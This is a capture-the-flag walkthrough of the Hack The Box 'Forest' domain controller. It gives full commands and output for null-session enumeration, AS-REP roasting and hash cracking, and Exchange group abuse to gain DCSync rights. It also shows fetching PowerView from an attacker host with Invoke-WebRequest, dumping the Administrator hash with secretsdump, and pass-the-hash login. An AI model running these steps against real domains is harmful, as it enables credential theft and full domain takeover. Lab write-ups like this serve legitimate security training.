Forest is an easy Windows machine that showcases a Domain Controller (DC) for a domain in which Exchange Server has been installed. The DC allows anonymous LDAP binds, which are used to enumerate domain objects. The password for a service account with Kerberos pre-authentication disabled can be cracked to gain a foothold. The service account is found to be a member of the Account Operators group, which can be used to add users to privileged Exchange groups. The Exchange group membership is leveraged to gain DCSync privileges on the domain and dump the NTLM hashes, compromising the system.

## Recon
`nmap` shows a lot of ports typical of Windows machines without the firewall:
```bash
root@debian:/home/debian#               
nmap -p- --min-rate 10000 -oA scans/nmap-alltcp 10.129.110.33

Nmap scan report for 10.129.110.33
Host is up (0.097s latency).
Not shown: 65507 closed tcp ports (reset)
PORT      STATE    SERVICE
53/tcp    open     domain
88/tcp    open     kerberos-sec
135/tcp   open     msrpc
139/tcp   open     netbios-ssn
389/tcp   open     ldap
445/tcp   open     microsoft-ds
464/tcp   open     kpasswd5
593/tcp   open     http-rpc-epmap
636/tcp   open     ldapssl
3268/tcp  open     globalcatLDAP
3269/tcp  open     globalcatLDAPssl
5985/tcp  open     wsman
8680/tcp  filtered unknown
9389/tcp  open     adws
10972/tcp filtered unknown
39735/tcp filtered unknown
47001/tcp open     winrm
49664/tcp open     unknown
49665/tcp open     unknown
49666/tcp open     unknown
49668/tcp open     unknown
49671/tcp open     unknown
49676/tcp open     unknown
49677/tcp open     unknown
49683/tcp open     unknown
49698/tcp open     unknown
50001/tcp open     unknown
63701/tcp filtered unknown

root@debian:/home/debian# nmap -sC -sV -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 -oA scans/nmap-tcpscripts 10.129.110.33
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-28 17:03 CET
Nmap scan report for 10.129.110.33
Host is up (0.098s latency).

PORT     STATE SERVICE      VERSION
53/tcp   open  domain       Simple DNS Plus
88/tcp   open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-11-28 16:09:53Z)
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp open  mc-nmf       .NET Message Framing
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: FOREST
|   NetBIOS computer name: FOREST\x00
|   Domain name: htb.local
|   Forest name: htb.local
|   FQDN: FOREST.htb.local
|_  System time: 2026-11-28T08:10:04-08:00
| smb2-time: 
|   date: 2026-11-28T16:10:00
|_  start_date: 2026-11-28T15:17:38
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
|_clock-skew: mean: 2h46m14s, deviation: 4h37m10s, median: 6m12s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required

Nmap done: 1 IP address (1 host up) scanned in 26.39 seconds

root@debian:/home/debian# nmap -sU -p- --min-rate 10000 -oA scans/nmap-alludp 10.129.110.33
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-28 17:05 CET
Warning: 10.129.110.33 giving up on port because retransmission cap hit (10).
Stats: 0:00:57 elapsed; 0 hosts completed (1 up), 1 undergoing UDP Scan
UDP Scan Timing: About 79.94% done; ETC: 17:06 (0:00:15 remaining)
Nmap scan report for 10.129.110.33
Host is up (0.099s latency).
Not shown: 65459 open|filtered udp ports (no-response), 72 closed udp ports (port-unreach)
PORT    STATE SERVICE
53/udp  open  domain
88/udp  open  kerberos-sec
123/udp open  ntp
389/udp open  ldap

Nmap done: 1 IP address (1 host up) scanned in 73.23 seconds
```
Windows Server 2016 hosting a domain `htb.local` with `FOREST.htb.local` .
Also a Domain Controller within a Active Directory Environment running basic AD features such as SMB, LDAP, DNS, Kerberos, and RPC.

This looks like a domain controller. I’ll also notice TCP/5985, which means if I can find credentials for a user, I might be able to get a an get a shell over WinRM.

**Let’s start with Enumeratin an AD environment!**

## User Enumeration
Active Directory users can also be enumerated if SMB permits null authentication. To achieve this, we can utilize a well-known tool called **enum4linux**. This tool acts as a wrapper for various RPC client tools, streamlining the enumeration process and making it highly efficient and user-friendly.
```bash
root@debian:/home/debian/enum4linux# ./enum4linux.pl -v 10.129.110.33

Target ........... 10.129.110.33
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none, admin, user, test, backup, operator, supervisor, poweruser, developer, it, helpdesk, support, sysadmin, sql, sqldba, exchange, iis, ftp, invitado, administrador, soporte, usuario, prueba

index: 0xff4 RID: 0x1f6 acb: 0x00000011 Account: krbtgt	Name: (null)	Desc: Key Distribution Center Service Account
index: 0x2360 RID: 0x47a acb: 0x00000210 Account: lucinda	Name: Lucinda Berger	Desc: (null)
index: 0x236a RID: 0x47f acb: 0x00000210 Account: mark	Name: Mark Brandt	Desc: (null)
index: 0x236b RID: 0x480 acb: 0x00000210 Account: santi	Name: Santi Rodriguez	Desc: (null)
index: 0x235c RID: 0x479 acb: 0x00000210 Account: sebastien	Name: Sebastien Caron	Desc: (null)
index: 0x215a RID: 0x468 acb: 0x00020011 Account: SM_1b41c9286325456bb	Name: Microsoft Exchange Migration	Desc: (null)
index: 0x2161 RID: 0x46c acb: 0x00020011 Account: SM_1ffab36a2f5f479cb	Name: SystemMailbox{8cc370d3-822a-4ab8-a926-bb94bd0641a9}	Desc: (null)
index: 0x2156 RID: 0x464 acb: 0x00020011 Account: SM_2c8eef0a09b545acb	Name: Microsoft Exchange Approval Assistant	Desc: (null)
index: 0x2159 RID: 0x467 acb: 0x00020011 Account: SM_681f53d4942840e18	Name: Discovery Search Mailbox	Desc: (null)
index: 0x2158 RID: 0x466 acb: 0x00020011 Account: SM_75a538d3025e4db9a	Name: Microsoft Exchange	Desc: (null)
index: 0x215c RID: 0x46a acb: 0x00020011 Account: SM_7c96b981967141ebb	Name: E4E Encryption Store - Active	Desc: (null)
index: 0x215b RID: 0x469 acb: 0x00020011 Account: SM_9b69f1b9d2cc45549	Name: Microsoft Exchange Federation Mailbox	Desc: (null)
index: 0x215d RID: 0x46b acb: 0x00020011 Account: SM_c75ee099d0a64c91b	Name: Microsoft Exchange	Desc: (null)
index: 0x2157 RID: 0x465 acb: 0x00020011 Account: SM_ca8c2ed5bdab4dc9b	Name: Microsoft Exchange	Desc: (null)
index: 0x2365 RID: 0x47b acb: 0x00010210 Account: svc-alfresco	Name: svc-alfresco	Desc: (null)
```
If null sessions are allowed, the tool will generate a substantial amount of data, including a complete enumeration of all user accounts.
### SMB - TCP 445
Neither `smbmap` nor `smbclient` will allow me to list shares without a password:
```bash
root@debian:/home/debian# smbmap -H 10.129.110.33

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                      
[!] Access denied on 10.129.110.33, no fun for you...                                                                        
[*] Closed 1 connections                                                                                                     
root@debian:/home/debian# smbclient -N -L //10.129.110.33
Anonymous login successful

	Sharename       Type      Comment
	---------       ----      -------
SMB1 disabled -- no workgroup available

```
Lets test something else!
### RPC - TCP 445
I can try to check over RPC to enumerate users. BlackHills has a [good post on this](https://www.blackhillsinfosec.com/password-spraying-other-fun-with-rpcclient/)
I’ll connect with null auth:
```bash
root@debian:/home/debian# rpcclient -U "" -N 10.129.110.33
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[$331000-VK4ADACQNUCA] rid:[0x463]
user:[SM_2c8eef0a09b545acb] rid:[0x464]
user:[SM_ca8c2ed5bdab4dc9b] rid:[0x465]
user:[SM_75a538d3025e4db9a] rid:[0x466]
user:[SM_681f53d4942840e18] rid:[0x467]
user:[SM_1b41c9286325456bb] rid:[0x468]
user:[SM_9b69f1b9d2cc45549] rid:[0x469]
user:[SM_7c96b981967141ebb] rid:[0x46a]
user:[SM_c75ee099d0a64c91b] rid:[0x46b]
user:[SM_1ffab36a2f5f479cb] rid:[0x46c]
user:[HealthMailboxc3d7722] rid:[0x46e]
user:[HealthMailboxfc9daad] rid:[0x46f]
user:[HealthMailboxc0a90c9] rid:[0x470]
user:[HealthMailbox670628e] rid:[0x471]
user:[HealthMailbox968e74d] rid:[0x472]
user:[HealthMailbox6ded678] rid:[0x473]
user:[HealthMailbox83d6781] rid:[0x474]
user:[HealthMailboxfd87238] rid:[0x475]
user:[HealthMailboxb01ac64] rid:[0x476]
user:[HealthMailbox7108a4e] rid:[0x477]
user:[HealthMailbox0659cc1] rid:[0x478]
user:[sebastien] rid:[0x479]
user:[lucinda] rid:[0x47a]
user:[svc-alfresco] rid:[0x47b]
user:[andy] rid:[0x47e]
user:[mark] rid:[0x47f]
user:[santi] rid:[0x480]
rpcclient $> 
```
This for users and we can list as well for Groups:
```bash
rpcclient $> enumdomgroups
group:[Enterprise Read-only Domain Controllers] rid:[0x1f2]
group:[Domain Admins] rid:[0x200]
group:[Domain Users] rid:[0x201]
group:[Domain Guests] rid:[0x202]
group:[Domain Computers] rid:[0x203]
group:[Domain Controllers] rid:[0x204]
group:[Schema Admins] rid:[0x206]
group:[Enterprise Admins] rid:[0x207]
group:[Group Policy Creator Owners] rid:[0x208]
group:[Read-only Domain Controllers] rid:[0x209]
group:[Cloneable Domain Controllers] rid:[0x20a]
group:[Protected Users] rid:[0x20d]
group:[Key Admins] rid:[0x20e]
group:[Enterprise Key Admins] rid:[0x20f]
group:[DnsUpdateProxy] rid:[0x44e]
group:[Organization Management] rid:[0x450]
group:[Recipient Management] rid:[0x451]
group:[View-Only Organization Management] rid:[0x452]
group:[Public Folder Management] rid:[0x453]
group:[UM Management] rid:[0x454]
group:[Help Desk] rid:[0x455]
group:[Records Management] rid:[0x456]
group:[Discovery Management] rid:[0x457]
group:[Server Management] rid:[0x458]
group:[Delegated Setup] rid:[0x459]
group:[Hygiene Management] rid:[0x45a]
group:[Compliance Management] rid:[0x45b]
group:[Security Reader] rid:[0x45c]
group:[Security Administrator] rid:[0x45d]
group:[Exchange Servers] rid:[0x45e]
group:[Exchange Trusted Subsystem] rid:[0x45f]
group:[Managed Availability Servers] rid:[0x460]
group:[Exchange Windows Permissions] rid:[0x461]
group:[ExchangeLegacyInterop] rid:[0x462]
group:[$D31000-NSEL5BRJ63V7] rid:[0x46d]
group:[Service Accounts] rid:[0x47c]
group:[Privileged IT Accounts] rid:[0x47d]
group:[test] rid:[0x13ed]
rpcclient $> 
```
I can also look at a group for it’s members. For example, the Domain Admins group has one member, rid 0x1f4:
```bash
rpcclient $> querygroup 0x200      
	Group Name:	    Domain Admins
	Description:	Designated administrators of the domain
	Group Attribute:7
	Num Members:1
rpcclient $> querygroupmem 0x200
	rid:[0x1f4] attr:[0x7]
rpcclient $> 
```
Since its a group admin, so we found that this is the Administrator account:
```bash
rpcclient $> queryuser 0x1f4 
	User Name   :	Administrator
	Full Name   :	Administrator
	Home Drive  :	
	Dir Drive   :	
	Profile Path:	
	Logon Script:	
	Description :	Built-in account for administering the computer/domain
	Workstations:	
	Comment     :	
	Remote Dial :
	Logon Time               :	Sat, 28 Nov 2026 16:18:33 CET
	Logoff Time              :	Thu, 01 Jan 1970 01:00:00 CET
	Kickoff Time             :	Thu, 01 Jan 1970 01:00:00 CET
	Password last set Time   :	Tue, 31 Aug 2021 02:51:59 CEST
	Password can change Time :	Wed, 01 Sep 2021 02:51:59 CEST
	Password must change Time:	Thu, 14 Sep 30828 04:48:05 CEST
	unknown_2[0..31]...
	user_rid :	0x1f4
	group_rid:	0x201
	acb_info :	0x00000010
	fields_present:	0x00ffffff
	logon_divs:	168
	bad_password_count:	0x00000000
	logon_count:	0x00000068
	padding1[0..7]...
	logon_hrs[0..21]...
rpcclient $> 
```
### AS-REP Roasting
User accounts configured without Kerberos pre-authentication are vulnerable to an AS-REP Roasting attack. This allows us to request the user’s Kerberos TGT (Ticket Granting Ticket) without any prior authentication. The TGT is encrypted using the user’s password, enabling us to retrieve the encrypted hash and crack it offline to uncover the password.
Users found with either the enum4linux or by rpc:
```bash
root@debian:/home/debian# nano users.txt
root@debian:/home/debian# cat users.txt 
Administrator
andy
lucinda
mark
santi
sebastien
svc-alfresco
```
Now I can use the Impacket tool [`GetNPUsers.py`](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py) to try to get a hash for each user, and I find one for the svc-alfresco account:
```bash
GetNPUsers.py htb.local/svc-alfresco -no-pass -dc-ip 10.129.110.33 > asrep.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Getting TGT for svc-alfresco
$krb5asrep$23$svc-alfresco@HTB.LOCAL:dc0a4cc76e1fbf3b100caa0110819605$381819fbdac92a4f409b1a6aa86672ff90cb41538e32518524eb9f40f0e3d8f6b2ae76fb45d834a99077757e81ba8796117e1b41ae4ee72a68b16acb064b1b0b1fe8e4342059fe519ce879ef2fd3d3662345bb07880def24d600afa98a43c6efe07383615d081da7881ed2aa71c2a0c55f0818281d59767a8931f9594482c908763efa9814ad918f9dee5b529fbea8a8a3180da19a40be24125c609295e3347b99151a72664cbaa361bc06d58689f0f1476a59ca0323e6e33742254a39928e593959b67c96c06cd08034df375313b301ff43a84e683f4cf6ba9b80d379cea99652c9630d4cd0
```
### Crack Hash
```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt --force
...[snip]...
$krb5asrep$23$svc-alfresco@HTB.LOCAL:66892285bda01ecb4ccc10e3547f2484$9e3d994eddffa45ee4f2ab76180995d806de6703628c7bd133b19a5dc86b190623089ecf720e276c5e02f1d9e664d8a5e505432ab1b9e39770044732a793b53811ceb0230a2c0f724f76915ded4d39a45619b45f81e233598d6e3d80811aec1075bc31a0ae6468aaae55b99ad822edebb7b6c2a8afb51abcf30c67d60e643d509ff8e40d8d9e47094c393ed1fe6aceb954416255d4215e07f93210ae6380998b5b5ca875ecff2516f7d774dd89bc9797478e0b685f08f917377c2b4ccc890c18173b0561c41e79b5d9dc53557edb14fdd90b2e2d1264a50835af0150d02a2505366a102350b0:s3rvice
...[snip]...
```
We can view the password here at the end is "s3rvice"
### Netexec
```bash
root@debian:/home/debian/Downloads# netexec smb 10.129.110.33 -u "svc-alfresco" -p "s3rvice"
[*] Copying default configuration file
SMB         10.129.110.33   445    FOREST           [*] Windows Server 2016 Standard 14393 x64 (name:FOREST) (domain:htb.local) (signing:True) (SMBv1:True) (Null Auth:True) (DC:True)
SMB         10.129.110.33   445    FOREST           [+] htb.local\svc-alfresco:s3rvice 
```
For PrivEsc we need to use **BloodHound** 
It’s essential to analyze how far the user’s privileges extend and identify potential paths for further exploitation.
```bash
root@debian:/home/debian/Downloads# sudo cp /etc/resolv.conf /etc/resolv.conf.bak
echo "nameserver 10.129.110.33" | sudo tee /etc/resolv.conf
nameserver 10.129.110.33
root@debian:/home/debian/Downloads# bloodhound-python -d htb.local -u svc-alfresco -p s3rvice -ns 10.129.110.33 --dns-tcp -c all --zip
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: htb.local
INFO: Getting TGT for user
INFO: Connecting to LDAP server: FOREST.htb.local
INFO: Testing resolved hostname connectivity dead:beef::b993:d53b:2bbc:cc64
INFO: Trying LDAP connection to dead:beef::b993:d53b:2bbc:cc64
WARNING: Kerberos auth to LDAP failed, trying NTLM
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 2 computers
INFO: Connecting to LDAP server: FOREST.htb.local
INFO: Testing resolved hostname connectivity dead:beef::b993:d53b:2bbc:cc64
INFO: Trying LDAP connection to dead:beef::b993:d53b:2bbc:cc64
WARNING: Kerberos auth to LDAP failed, trying NTLM
INFO: Found 32 users
INFO: Found 76 groups
INFO: Found 2 gpos
INFO: Found 15 ous
INFO: Found 20 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: EXCH01.htb.local
INFO: Querying computer: FOREST.htb.local
WARNING: Failed to get service ticket for FOREST.htb.local, falling back to NTLM auth
CRITICAL: CCache file is not found. Skipping...
WARNING: DCE/RPC connection failed: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Done in 00M 29S
INFO: Compressing output into 20261128175741_bloodhound.zip
```

![BloodHound attack path](../screenshots/forest/01-bloodhound-path.png)
`svc-alfresco` → (belongs to) → `Account Operators` group  (Account Operators has Generic All privilege on the Exchange Windows Permissions group. If I right click on the edge in Bloodhound, and select help, there’s an “Abuse Info” tab in the pop up that displays:) → (can add members to) → `Exchange Windows Permissions` group → (holds WriteDACL permissions on the domain object) → `HTB.LOCAL` domain.

`svc-alfresco` belongs to the `Account Operators` group, which allows it to modify members of certain groups. Since the `Exchange Windows Permissions` group has `WriteDacl` permissions on the `HTB.LOCAL` domain object, an attacker can leverage the membership of `svc-alfresco` to join the group, then modify the domain ACL to grant themselves DCSync (Directory Replication) permissions, ultimately obtaining the hash of the Domain Admin `Administrator`.

Since `svc-alfresco` is a member of `Account Operators`, you can execute this operation directly. You can do this on Linux using `netexec` or use `net.exe` on Windows.
### WinRM
Lets try with [Evil-WinRM](https://github.com/Hackplayers/evil-winrm), and it works:
```bash
evil-winrm -i 10.129.110.33 -u "svc-alfresco" -p "s3rvice"
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful

*Evil-WinRM* PS C:\Users\svc-alfresco\Documents> net group "Exchange Windows Permissions" svc-alfresco /add /domain

The command completed successfully.
```
Then we exit and reconnect again to refresh the token
```bash
evil-winrm -i 10.129.110.33 -u "svc-alfresco" -p "s3rvice"
*Evil-WinRM* PS C:\Users\svc-alfresco> cd "C:/Users/svc-alfresco/Desktop/"
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> ls


    Directory: C:\Users\svc-alfresco\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       11/28/2026   7:18 AM             34 user.txt


*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> cat "C:/Users/svc-alfresco/Desktop/user.txt"
df2c029e9******************
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop>
```
## Privilege Escalation
### Add Yourself to the Privileged Group
```bash
net group "Exchange Windows Permissions" svc-alfresco /add /domain
...
Members
svc-alfresco
The command completed successfully.
```
Now we have `WriteDacl` permissions over the domain object and can modify the ACL to give yourself replication rights. Use Impacket's `dacledit.py`

![Exchange Windows Permissions abuse](../screenshots/forest/02-exchange-group-abuse.png)

#### Grant DCSync Privileges
since `svc-alfresco` is in the `Account Operators` group and has `GenericAll` permission on the `Exchange Windows Permissions` group, you can directly create a new account, add it to the group, and then use the new account to perform the operation. The new account's token is clean and will definitely contain the group SID.
```bash
root@debian:/home/debian# evil-winrm -i 10.129.110.33 -u "svc-alfresco" -p "s3rvice"
```

_We created a fresh user (`user1`) because the `svc-alfresco` token refused to refresh properly in this environment._
```powershell
*Evil-WinRM* PS C:\> net user user123 P@ssw0rd123! /add /domain
The command completed successfully.

*Evil-WinRM* PS C:\> net group "Exchange Windows Permissions" user123 /add /domain
The command completed successfully.

*Evil-WinRM* PS C:\> net localgroup "Remote Management Users" user123 /add
The command completed successfully.
```
Then inside WInRM as new user123:
```bash
*Evil-WinRM* PS C:\Users\user123\Documents> Invoke-WebRequest -Uri "http://10.10.14.38:8000/PowerView.ps1" -OutFile ".\PowerView.ps1"
*Evil-WinRM* PS C:\Users\user123\Documents> Import-Module .\PowerView.ps1
*Evil-WinRM* PS C:\Users\user123\Documents> Add-DomainObjectAcl -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity user123 -Rights DCSync -Verbose
Verbose: [Get-DomainSearcher] search base: LDAP://DC=htb,DC=local
Verbose: [Get-DomainObject] Get-DomainObject filter string: (&(|(|(samAccountName=user123)(name=user123)(displayname=user123))))
Verbose: [Get-DomainSearcher] search base: LDAP://DC=htb,DC=local
Verbose: [Get-DomainObject] Extracted domain 'htb.local' from 'DC=htb,DC=local'
Verbose: [Get-DomainSearcher] search base: LDAP://DC=htb,DC=local
Verbose: [Get-DomainObject] Get-DomainObject filter string: (&(|(distinguishedname=DC=htb,DC=local)))
Verbose: [Add-DomainObjectAcl] Granting principal CN=user123,CN=Users,DC=htb,DC=local 'DCSync' on DC=htb,DC=local
Verbose: [Add-DomainObjectAcl] Granting principal CN=user123,CN=Users,DC=htb,DC=local rights GUID '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2' on DC=htb,DC=local
Verbose: [Add-DomainObjectAcl] Granting principal CN=user123,CN=Users,DC=htb,DC=local rights GUID '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' on DC=htb,DC=local
Verbose: [Add-DomainObjectAcl] Granting principal CN=user123,CN=Users,DC=htb,DC=local rights GUID '89e95b76-444d-4c62-991a-0facbeda640c' on DC=htb,DC=local
*Evil-WinRM* PS C:\Users\user123\Documents> 
```
Then by using ´secretdump`
```bash
root@debian:/home/debian# secretsdump.py htb.local/user123:'P@ssw0rd123!'@10.129.110.33 -just-dc-user Administrator
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6:::
[*] Kerberos keys grabbed
htb.local\Administrator:aes256-cts-hmac-sha1-96:910e4c922b7516d4a27f05b5ae6a147578564284fff8461a02298ac9263bc913
htb.local\Administrator:aes128-cts-hmac-sha1-96:b5880b186249a067a5f6b814a23ed375
htb.local\Administrator:des-cbc-md5:c1e049c71f57343b
[*] Cleaning up... 
```
Use Pass-the-Hash to log in as Administrator:
```powershell
root@debian:/home/debian# evil-winrm -i 10.129.110.33 -u "Administrator" -H "32693b11e6aa90eb43d32c72a07ceea6"
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> 
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd C:\Users\Administrator\Desktop\
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       11/28/2026   7:18 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat "C:/Users/Administrator/Desktop/root.txt"
57672520**********
```


